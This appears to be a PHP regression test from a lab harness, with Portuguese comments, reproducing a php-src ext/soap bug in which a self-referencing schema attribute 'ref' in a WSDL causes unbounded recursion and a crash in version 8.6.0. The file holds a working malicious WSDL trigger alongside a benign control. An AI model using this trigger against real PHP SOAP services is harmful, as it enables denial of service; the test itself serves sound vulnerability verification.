<?php
// Retro-teste do acoplador php (php-src): GHSA-m3cq-rxj5-32q9 (CVE-2026-151055). Um atributo de
// schema declarado no topo com `ref` apontando para si mesmo faz o ext/soap se resolver sem fim ao
// carregar o WSDL. Vulnerável: 8.6.0 (o filho cai com stack-overflow do AddressSanitizer).
// Corrigido: 8.6.1 ("Parsing Schema: recursive attribute 'ref' attribute", SoapFault, sem queda).
echo "EXECUCAO_NONCE: __NONCE__\n";
try {
    if (!function_exists('batedor_filho')) {
        throw new RuntimeException('a sonda do lab não carregou');
    }
    $wsdl = function (string $atributo): string {
        return <<<XML
<?xml version="1.0"?>
<definitions xmlns="http://schemas.xmlsoap.org/wsdl/" xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/"
  xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:tns="urn:batedor" targetNamespace="urn:batedor">
  <types>
    <xsd:schema targetNamespace="urn:batedor">
      $atributo
      <xsd:complexType name="T"><xsd:sequence><xsd:element name="v" type="xsd:string"/></xsd:sequence></xsd:complexType>
    </xsd:schema>
  </types>
  <message name="m"><part name="p" type="tns:T"/></message>
  <portType name="P"><operation name="o"><input message="tns:m"/><output message="tns:m"/></operation></portType>
  <binding name="B" type="tns:P">
    <soap:binding style="rpc" transport="http://schemas.xmlsoap.org/soap/http"/>
    <operation name="o"><soap:operation soapAction="o"/>
      <input><soap:body use="literal" namespace="urn:batedor"/></input>
      <output><soap:body use="literal" namespace="urn:batedor"/></output></operation>
  </binding>
  <service name="S"><port name="X" binding="tns:B"><soap:address location="http://127.0.0.1/"/></port></service>
</definitions>
XML;
    };
    $dir = is_writable('/poc') ? '/poc' : sys_get_temp_dir();
    file_put_contents("$dir/bom.wsdl", $wsdl('<xsd:attribute name="A" type="xsd:string"/>'));
    file_put_contents("$dir/mau.wsdl", $wsdl('<xsd:attribute ref="tns:A"/>'));
    $gatilho = fn (string $arq) => '<?php try { $c = new SoapClient(' . var_export($arq, true)
        . ', ["cache_wsdl" => WSDL_CACHE_NONE]); echo "carregou"; } catch (SoapFault $e) { echo "SoapFault: ", $e->getMessage(); }';

    $ok = batedor_filho($gatilho("$dir/bom.wsdl"));
    if ($ok['codigo'] !== 0 || $ok['saida'] !== 'carregou' || $ok['sanitizer'] !== null) {
        throw new RuntimeException('o WSDL inofensivo não carregou: ' . json_encode([$ok['codigo'], $ok['saida'], substr($ok['erro'], 0, 300)]));
    }
    echo "CONTROLE_POSITIVO_OK: __NONCE__\n";

    $r = batedor_filho($gatilho("$dir/mau.wsdl"));
    if ($r['sanitizer'] !== null) {
        echo "EFEITO_OBSERVADO: __NONCE__ ", $r['sanitizer'], " em ", $r['quadro'] ?? '(sem quadro do PHP)', "\n";
    } else {
        echo "o WSDL com o atributo autorreferente não derrubou: código ", $r['codigo'], "; ", substr($r['saida'], 0, 300), "\n";
        echo "CONTROLE_NEGATIVO_QUIETO: __NONCE__\n";
    }
} catch (Throwable $e) {
    echo "ERRO_HARNESS: ", $e->getMessage(), "\n";
}
